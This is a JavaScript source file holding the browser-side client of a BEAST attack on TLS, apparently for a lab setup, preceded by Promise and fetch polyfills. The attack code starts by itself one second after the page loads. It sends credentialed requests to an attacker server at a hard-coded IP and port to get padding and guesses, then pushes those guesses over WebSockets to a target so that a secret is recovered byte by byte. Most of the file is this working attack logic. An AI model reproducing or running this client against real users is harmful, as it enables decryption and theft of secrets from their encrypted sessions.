// Polyfill for Promise if not available
if (typeof Promise === 'undefined') {
    window.Promise = function(executor) {
        var self = this;
        this.state = 'pending';
        this.value = null;
        this.onFulfilled = [];
        this.onRejected = [];
        
        function resolve(value) {
            if (self.state === 'pending') {
                self.state = 'fulfilled';
                self.value = value;
                self.onFulfilled.forEach(function(callback) {
                    callback(value);
                });
            }
        }
        
        function reject(reason) {
            if (self.state === 'pending') {
                self.state = 'rejected';
                self.value = reason;
                self.onRejected.forEach(function(callback) {
                    callback(reason);
                });
            }
        }
        
        try {
            executor(resolve, reject);
        } catch (error) {
            reject(error);
        }
    };
    
    Promise.prototype.then = function(onFulfilled, onRejected) {
        var self = this;
        return new Promise(function(resolve, reject) {
            function handleFulfilled(value) {
                try {
                    var result = onFulfilled ? onFulfilled(value) : value;
                    if (result && typeof result.then === 'function') {
                        result.then(resolve, reject);
                    } else {
                        resolve(result);
                    }
                } catch (error) {
                    reject(error);
                }
            }
            
            function handleRejected(reason) {
                try {
                    if (onRejected) {
                        var result = onRejected(reason);
                        if (result && typeof result.then === 'function') {
                            result.then(resolve, reject);
                        } else {
                            resolve(result);
                        }
                    } else {
                        reject(reason);
                    }
                } catch (error) {
                    reject(error);
                }
            }
            
            if (self.state === 'fulfilled') {
                setTimeout(function() { handleFulfilled(self.value); }, 0);
            } else if (self.state === 'rejected') {
                setTimeout(function() { handleRejected(self.value); }, 0);
            } else {
                self.onFulfilled.push(handleFulfilled);
                self.onRejected.push(handleRejected);
            }
        });
    };
    
    Promise.prototype.catch = function(onRejected) {
        return this.then(null, onRejected);
    };
    
    Promise.resolve = function(value) {
        return new Promise(function(resolve) {
            resolve(value);
        });
    };
    
    Promise.reject = function(reason) {
        return new Promise(function(resolve, reject) {
            reject(reason);
        });
    };
}

// Polyfill for fetch if not available
if (typeof fetch === 'undefined') {
    window.fetch = function(url, options) {
        return new Promise(function(resolve, reject) {
            var xhr = null;
            
            try {
                xhr = new XMLHttpRequest();
                console.log('[FETCH_POLYFILL] XMLHttpRequest created successfully');
            } catch (xhrError) {
                console.error('[FETCH_POLYFILL] Failed to create XMLHttpRequest', {
                    error: xhrError.message,
                    name: xhrError.name
                });
                var error = new Error('Failed to create XMLHttpRequest: ' + xhrError.message);
                error.originalError = xhrError;
                reject(error);
                return;
            }
            
            var method = (options && options.method) || 'GET';
            
            console.log('[FETCH_POLYFILL] Starting request', {
                url: url,
                method: method,
                hasBody: !!(options && options.body),
                bodyLength: (options && options.body) ? String(options.body).length : 0
            });
            
            xhr.onload = function() {
                console.log('[FETCH_POLYFILL] onload triggered', {
                    url: url,
                    status: xhr.status,
                    statusText: xhr.statusText,
                    responseLength: xhr.response ? xhr.response.length : 0,
                    contentType: xhr.getResponseHeader('content-type')
                });
                resolve({
                    ok: xhr.status >= 200 && xhr.status < 300,
                    status: xhr.status,
                    statusText: xhr.statusText,
                    headers: {
                        'content-type': xhr.getResponseHeader('content-type')
                    },
                    json: function() {
                        try {
                            var parsed = JSON.parse(xhr.responseText || '{}');
                            console.log('[FETCH_POLYFILL] json() parsed successfully', {
                                url: url,
                                keysCount: Object.keys(parsed).length
                            });
                            return Promise.resolve(parsed);
                        } catch (parseError) {
                            console.error('[FETCH_POLYFILL] json() parse error', {
                                error: parseError.message,
                                errorName: parseError.name,
                                url: url,
                                responseText: (xhr.responseText || '').substring(0, 500)
                            });
                            return Promise.reject(parseError);
                        }
                    },
                    text: function() {
                        console.log('[FETCH_POLYFILL] text() called', {url: url});
                        return Promise.resolve(xhr.responseText);
                    }
                });
            };
            
            xhr.onerror = function() {
                console.error('[FETCH_POLYFILL] onerror triggered', {
                    url: url,
                    status: xhr.status,
                    statusText: xhr.statusText,
                    readyState: xhr.readyState,
                    networkError: true
                });
                var error = new Error('Network error fetching ' + url + ' (Status: ' + xhr.status + ')');
                error.name = 'NetworkError';
                reject(error);
            };

            xhr.ontimeout = function() {
                console.error('[FETCH_POLYFILL] ontimeout triggered', {
                    url: url,
                    timeout: xhr.timeout
                });
                var error = new Error('Timeout fetching ' + url);
                error.name = 'TimeoutError';
                reject(error);
            };

            xhr.onprogress = function(event) {
                console.log('[FETCH_POLYFILL] progress', {
                    url: url,
                    loaded: event.loaded,
                    total: event.total
                });
            };

            try {
                console.log('[FETCH_POLYFILL] Setting XMLHttpRequest properties', {
                    url: url,
                    method: method
                });
                
                console.log('[FETCH_POLYFILL] withCredentials=true set');
                var readyStateBeforeOpen = xhr.readyState;
                console.log('[FETCH_POLYFILL] Status before open()', {
                    url: url,
                    readyState: readyStateBeforeOpen,
                    UNSENT: 0,
                    OPENED: 1,
                    HEADERS_RECEIVED: 2,
                    LOADING: 3,
                    DONE: 4
                });
                
                xhr.open(method, url, true);
                console.log('[FETCH_POLYFILL] open() succeeded', {
                    url: url,
                    method: method,
                    readyStateAfterOpen: xhr.readyState
                });
                
                if (options && options.timeout) {
                    xhr.timeout = options.timeout;
                    console.log('[FETCH_POLYFILL] Set timeout to ' + options.timeout + 'ms');
                }
                
                var sendBody = options && options.body ? options.body : null;
                console.log('[FETCH_POLYFILL] About to send request', {
                    url: url,
                    method: method,
                    sendingBody: !!sendBody,
                    bodyLength: sendBody ? String(sendBody).length : 0,
                    readyStateBeforeSend: xhr.readyState
                });
                
                xhr.withCredentials = true;
                xhr.send(sendBody);
                console.log('[FETCH_POLYFILL] send() succeeded', {
                    url: url,
                    readyStateAfterSend: xhr.readyState
                });
                
            } catch (error) {
                console.error('[FETCH_POLYFILL] Exception during open/send', {
                    error: error.message,
                    errorName: error.name,
                    errorCode: error.code,
                    url: url,
                    method: method,
                    stack: error.stack,
                    keys: Object.keys(error),
                    isDOMException: error instanceof DOMException,
                    readyState: xhr ? xhr.readyState : 'xhr is null'
                });
                
                // If it's a DOMException, provide more context
                if (error instanceof DOMException || error.name === 'INVALID_STATE_ERR') {
                    console.error('[FETCH_POLYFILL] DOMException detected', {
                        code: error.code,
                        INVALID_STATE_ERR: 11,
                        INVALID_ACCESS_ERR: 15,
                        NETWORK_ERR: 19,
                        ABORT_ERR: 20
                    });
                }
                
                var wrappedError = new Error('XMLHttpRequest error: ' + error.message);
                wrappedError.originalError = error;
                wrappedError.name = error.name;
                reject(wrappedError);
            }
        });
    };
}

var attackRunning = false;
var wsConnection = null;

var ATTACKER_HOST = '192.168.160.1';
var ATTACKER_PORT = '4444';
var TARGET_HOST = '192.168.160.1';
var TARGET_PORT = '443';
var ATTACKER_SERVER = 'https://' + ATTACKER_HOST + ':' + ATTACKER_PORT;
var TARGET_ENDPOINT = '/beast';

console.log('[SCRIPT LOADED] BEAST attack client initialized', {
    server: ATTACKER_SERVER,
    target: TARGET_HOST + ':' + TARGET_PORT + TARGET_ENDPOINT
});

function sleep(ms) {
    return new Promise(function(resolve) {
        setTimeout(resolve, ms);
    });
}

function stopAttack(reason, ws) {
    console.log('[ATTACK] Stopping attack loop:', reason);
    attackRunning = false;

    var socket = ws || wsConnection;
    if (!socket) {
        return;
    }

    if (socket.readyState === WebSocket.OPEN || socket.readyState === WebSocket.CONNECTING) {
        try {
            socket.close();
        } catch (closeError) {
            console.error('[ATTACK] Failed to close WebSocket during stop:', closeError);
        }
    }
}

function isBackendStoppedResponse(statusCode, body) {
    if (statusCode !== 400) {
        return false;
    }

    var message = body && body.error ? String(body.error).toLowerCase() : '';
    return message.indexOf('attack is not running') !== -1;
}

function startAttack() {
    if (attackRunning) {
        console.log('[ATTACK] Already running');
        return;
    }
    
    console.log('[ATTACK] Starting...');
    console.log('[ATTACK] ATTACKER_SERVER=' + ATTACKER_SERVER);
    attackRunning = true;
    
    // Call /start endpoint
    console.log('[ATTACK] Calling ' + ATTACKER_SERVER + '/start');
    fetch(ATTACKER_SERVER + '/start', {
        method: 'POST',
        credentials: 'include'
    })
    .then(function(response) {
        console.log('[ATTACK] /start response received', {
            status: response.status,
            ok: response.ok,
            statusText: response.statusText
        });
        if (!response.ok) {
            throw new Error('HTTP ' + response.status + ': ' + response.statusText);
        }
        return response.json();
    })
    .then(function(data) {
        console.log('[ATTACK] /start response data:', data);
        console.log('[ATTACK] Started successfully');
        mainAttackLoop();
    })
    .catch(function(error) {
        console.error('[ATTACK] Failed to start');
        console.error('[ATTACK] Error object:', error);
        console.error('[ATTACK] Error type:', typeof error);
        console.error('[ATTACK] Error instanceof Error:', error instanceof Error);
        console.error('[ATTACK] Error name:', error && error.name ? error.name : 'NO NAME');
        console.error('[ATTACK] Error message:', error && error.message ? error.message : 'NO MESSAGE');
        console.error('[ATTACK] Error toString:', error && error.toString ? error.toString() : 'NO TOSTRING');
        console.error('[ATTACK] Error stack:', error && error.stack ? error.stack : 'NO STACK');
        console.error('[ATTACK] Error keys:', error ? Object.keys(error) : 'ERROR IS NULL');
        
        // Try stringify
        try {
            console.error('[ATTACK] Error stringified:', JSON.stringify(error));
        } catch (e) {
            console.error('[ATTACK] Could not stringify error:', e.message);
        }
        
        attackRunning = false;
    });
}

function mainAttackLoop() {
    if (!attackRunning) {
        console.log('[ATTACK] Stopped');
        return;
    }
    
    console.log('[ATTACK] Getting padding...');
    
    // Get padding first
    fetch(ATTACKER_SERVER + '/get_padding', {
        credentials: 'include'
    })
    .then(function(response) {
        console.log('[ATTACK] /get_padding response received', {
            status: response.status,
            ok: response.ok
        });
        if (!response.ok) {
            throw new Error('HTTP ' + response.status + ' from /get_padding');
        }
        return response.json();
    })
    .then(function(data) {
        console.log('[ATTACK] /get_padding data:', data);
        if (data.error) {
            console.error('[ATTACK] get_padding error:', data.error);
            attackRunning = false;
            return;
        }
        
        var padding = data.padding || '';
        console.log('[ATTACK] Got padding, length=' + padding.length);
        
        // Connect WebSocket with padding query parameter
        console.log('[ATTACK] Opening WebSocket connection...');
        var wsUrl = 'wss://' + TARGET_HOST + ':' + TARGET_PORT + TARGET_ENDPOINT + '?pad=' + encodeURIComponent(padding);
        console.log('[ATTACK] WebSocket URL: ' + wsUrl);
        var ws = null;
        
        try {
            ws = new WebSocket(wsUrl);
            wsConnection = ws;
        } catch (error) {
            console.error('[ATTACK] WebSocket creation failed:', error);
            setTimeout(mainAttackLoop, 1000);
            return;
        }
        
        ws.onopen = function() {
            console.log('[ATTACK] WebSocket connected, readyState=' + ws.readyState);
            
            // Get initial guess
            console.log('[ATTACK] Calling ' + ATTACKER_SERVER + '/connect_socket_ack');
            fetch(ATTACKER_SERVER + '/connect_socket_ack', {
                credentials: 'include'
            })
            .then(function(response) {
                console.log('[ATTACK] /connect_socket_ack response received', {
                    status: response.status,
                    ok: response.ok
                });
                if (!response.ok) {
                    return response.json()
                    .catch(function() {
                        return {};
                    })
                    .then(function(body) {
                        if (isBackendStoppedResponse(response.status, body)) {
                            stopAttack('Backend stopped at /connect_socket_ack', ws);
                            return null;
                        }
                        throw new Error('HTTP ' + response.status + ' from /connect_socket_ack');
                    });
                }
                return response.json();
            })
            .then(function(data) {
                if (!data) {
                    return;
                }
                console.log('[ATTACK] /connect_socket_ack response data:', data);
                if (data.error) {
                    console.error('[ATTACK] connect_socket_ack error:', data.error);
                    ws.close();
                    return;
                }
                console.log('[ATTACK] Initial guess received, length=' + (data.guess ? data.guess.length : 0));
                innerAttackLoop(ws, data.guess);
            })
            .catch(function(error) {
                console.error('[ATTACK] Failed to get initial guess');
                console.error('[ATTACK] Error object:', error);
                console.error('[ATTACK] Error type:', typeof error);
                console.error('[ATTACK] Error instanceof Error:', error instanceof Error);
                console.error('[ATTACK] Error name:', error && error.name ? error.name : 'UNKNOWN');
                console.error('[ATTACK] Error message:', error && error.message ? error.message : 'UNKNOWN');
                console.error('[ATTACK] Error stack:', error && error.stack ? error.stack : 'NO STACK');
                console.error('[ATTACK] Error toString:', error && error.toString ? error.toString() : 'NO TOSTRING');
                try {
                    console.error('[ATTACK] Error stringified:', JSON.stringify(error));
                } catch (e) {
                    console.error('[ATTACK] Could not stringify error');
                }
                ws.close();
            });
        };
        
        ws.onerror = function(error) {
            console.error('[ATTACK] WebSocket error:', error);
        };
        
        ws.onclose = function() {
            wsConnection = null;
            if (attackRunning) {
                console.log('[ATTACK] WebSocket closed, restarting...');
                setTimeout(mainAttackLoop, 500);
                return;
            }

            console.log('[ATTACK] WebSocket closed after stop, no restart');
        };
    })
    .catch(function(error) {
        console.error('[ATTACK] Failed to get padding');
        console.error('[ATTACK] Error:', error);
        console.error('[ATTACK] Error name:', error && error.name ? error.name : 'UNKNOWN');
        console.error('[ATTACK] Error message:', error && error.message ? error.message : 'UNKNOWN');
        console.error('[ATTACK] Error stack:', error && error.stack ? error.stack : 'NO STACK');
        attackRunning = false;
        setTimeout(mainAttackLoop, 1000);
    });
}

function innerAttackLoop(ws, currentGuess) {
    console.log('[INNER_LOOP] Start | attackRunning=' + attackRunning + ' wsReady=' + (ws ? ws.readyState : 'null'));
    console.log('[INNER_LOOP] currentGuess length=' + (currentGuess ? currentGuess.length : 0) + ' first_50=' + (currentGuess ? currentGuess.substring(0, 50) : ''));
    
    if (!attackRunning) {
        console.log('[INNER_LOOP] attackRunning=false, closing ws');
        ws.close();
        return;
    }
    
    // Send guess over WebSocket
    if (ws.readyState === WebSocket.OPEN) {
        console.log('[INNER_LOOP] Sending guess to WebSocket');
        ws.send(currentGuess);
    } else {
        console.error('[INNER_LOOP] WebSocket not open, readyState=' + ws.readyState + ' (OPEN=' + WebSocket.OPEN + ')');
        return;
    }
    
    // Small delay before processing
    console.log('[INNER_LOOP] Sleeping 10ms...');
    sleep(10).then(function() {
        // Call /get_plaintext to process
        console.log('[INNER_LOOP] Calling ' + ATTACKER_SERVER + '/get_plaintext');
        return fetch(ATTACKER_SERVER + '/get_plaintext', {
            credentials: 'include'
        });
    })
    .then(function(response) {
        console.log('[INNER_LOOP] /get_plaintext response received', {
            status: response.status,
            ok: response.ok
        });
        if (!response.ok) {
            return response.json()
            .catch(function() {
                return {};
            })
            .then(function(body) {
                if (isBackendStoppedResponse(response.status, body)) {
                    stopAttack('Backend stopped at /get_plaintext', ws);
                    return null;
                }
                throw new Error('HTTP ' + response.status + ' from /get_plaintext');
            });
        }
        return response.json();
    })
    .then(function(data) {
        if (!data || !attackRunning) {
            return;
        }
        console.log('[INNER_LOOP] /get_plaintext data:', data);
        if (data.error) {
            console.error('[INNER_LOOP] get_plaintext error:', data.error);
            ws.close();
            return;
        }
        
        // Check status
        console.log('[INNER_LOOP] Calling ' + ATTACKER_SERVER + '/status');
        return fetch(ATTACKER_SERVER + '/status', {
            credentials: 'include'
        })
        .then(function(response) {
            console.log('[INNER_LOOP] /status response status=' + response.status);
            if (!response.ok) {
                return response.json()
                .catch(function() {
                    return {};
                })
                .then(function(body) {
                    if (isBackendStoppedResponse(response.status, body)) {
                        stopAttack('Backend stopped at /status', ws);
                        return null;
                    }
                    throw new Error('HTTP ' + response.status + ' from /status');
                });
            }
            return response.json();
        })
        .then(function(status) {
            if (!status || !attackRunning) {
                return;
            }
            console.log('[ATTACK] Status:', {
                recovered: status.recovered_bytes,
                num_bytes: status.num_bytes,
                guess_index: status.guess_index,
                is_running: status.is_running,
                secret_length: status.secret_length
            });
            
            // Stop immediately when backend reports attack is no longer running.
            if (!status.is_running) {
                stopAttack('Backend reported is_running=false', ws);
                return;
            }

            // Check if attack is complete
            if (status.num_bytes >= status.secret_length) {
                console.log('[ATTACK] Complete! Recovered:', status.recovered_bytes);
                console.log('[ATTACK] Hex:', status.recovered_hex);
                attackRunning = false;
                ws.close();
                return;
            }
            
            // Check if need to reset socket or found
            if (data.reset_socket || data.found) {
                console.log('[ATTACK] Reset socket or found, restarting WebSocket...');
                ws.close();
                return;
            }
            
            // Continue with next guess
            if (data.guess) {
                console.log('[INNER_LOOP] Have next guess, continuing');
                innerAttackLoop(ws, data.guess);
            } else {
                console.log('[INNER_LOOP] No guess in data, requesting next plaintext');
                // Request next state
                sleep(10).then(function() {
                    return fetch(ATTACKER_SERVER + '/get_plaintext', {
                        credentials: 'include'
                    });
                })
                .then(function(response) {
                    console.log('[INNER_LOOP] Next /get_plaintext response status=' + response.status);
                    if (!response.ok) {
                        return response.json()
                        .catch(function() {
                            return {};
                        })
                        .then(function(body) {
                            if (isBackendStoppedResponse(response.status, body)) {
                                stopAttack('Backend stopped at next /get_plaintext', ws);
                                return null;
                            }
                            throw new Error('HTTP ' + response.status + ' from next /get_plaintext');
                        });
                    }
                    return response.json();
                })
                .then(function(nextData) {
                    if (!nextData || !attackRunning) {
                        return;
                    }
                    console.log('[INNER_LOOP] next plaintext data:', nextData);
                    if (nextData.guess) {
                        innerAttackLoop(ws, nextData.guess);
                    } else {
                        console.log('[INNER_LOOP] No guess from next plaintext, closing');
                        ws.close();
                    }
                })
                .catch(function(error) {
                    console.error('[INNER_LOOP] Error fetching next plaintext');
                    console.error('[INNER_LOOP] Error:', error);
                    console.error('[INNER_LOOP] Error name:', error && error.name ? error.name : 'UNKNOWN');
                    console.error('[INNER_LOOP] Error message:', error && error.message ? error.message : 'UNKNOWN');
                    console.error('[INNER_LOOP] Error stack:', error && error.stack ? error.stack : 'NO STACK');
                    ws.close();
                });
            }
        });
    })
    .catch(function(error) {
        console.error('[ATTACK] Error in inner loop');
        console.error('[ATTACK] Error object:', error);
        console.error('[ATTACK] Error type:', typeof error);
        console.error('[ATTACK] Error name:', error && error.name ? error.name : 'UNKNOWN');
        console.error('[ATTACK] Error message:', error && error.message ? error.message : 'UNKNOWN');
        console.error('[ATTACK] Error stack:', error && error.stack ? error.stack : 'NO STACK');
        console.error('[ATTACK] Error toString:', error && error.toString ? error.toString() : 'NO TOSTRING');
        console.error('[ATTACK] Error keys:', error ? Object.keys(error) : 'ERROR IS NULL');
        try {
            console.error('[ATTACK] Error stringified:', JSON.stringify(error));
        } catch (e) {
            console.error('[ATTACK] Could not stringify error');
        }
        ws.close();
    });
}

// Auto-start attack when script loads
setTimeout(startAttack, 1000);